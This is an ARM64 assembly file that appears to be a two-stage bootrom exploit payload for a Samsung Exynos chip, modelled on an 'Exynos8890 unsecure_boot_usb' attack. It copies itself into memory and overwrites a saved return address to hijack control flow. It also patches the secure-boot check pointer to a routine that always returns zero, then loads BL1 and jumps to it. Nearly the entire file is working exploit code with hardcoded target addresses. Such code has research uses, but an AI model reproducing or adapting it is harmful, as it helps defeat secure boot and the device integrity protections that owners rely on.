.text
.global _start

// based on Exynos8890 unsecure_boot_usb

_start:
	b _stage1
	b _stage2

_stage1:
// set pshold
	mov     x0, #0x330c
	movk    x0, #0x11c8, lsl #16
	mov     w1, #0x5300
	str     w1, [x0]
// self-copy
	ldr w0, _dst_ptr
	ldr w1, _bl1_ptr
	mov w2, 0x200 // size
	mov w4, w0
_copy:
	ldr x3, [x1], #8
	str x3, [x0], #8
	subs x2, x2, #8
	bne _copy
	add x4, x4, #0x40
	br x4

// restore x20 & x22
	ldr w20, _evtbuf_ptr
	mov x22, x20

// restore x21
	mov w21, #0x0

// hijack future control flow
	ldr w0, _boot_usb_ra
	ldr w1, _dst_ptr
	add w1, w1, #0x4 // _stage2
	str w1, [x0]

// hehehe
	ldr w0, _fns_secure_boot
	ldr w1, _constant_zero_
	str w1, [x0]

// resume original execution
	ldr w0, _original_ra
	br x0


_stage2:
// call boot_usb to load signed BL1
	ldr w1, _boot_usb
	blr x1

// authenticate BL1
	mov w0, #0x1
	ldr w1, _auth_bl1
	blr x1

// invalidate all instruction caches
	ic iallu

// jump to BL1
	ldr w0, _jmp_bl1
	br x0


_bl1_ptr: .dword 0x02021800
_dst_ptr: .dword 0x02040000
_evtbuf_ptr: .dword 0x02021578
_boot_usb_ra: .dword 0x02020f70
_original_ra: .dword 0x00006d9c
_boot_usb: .dword 0x55e8
_auth_bl1: .dword 0x0001124c
_jmp_bl1: .dword 0x00018AB8
_fns_secure_boot: .dword 0x20200A8
_constant_one_: .dword 0x12B4 // always returns one
_constant_zero_: .dword 0xE1C // always returns zero
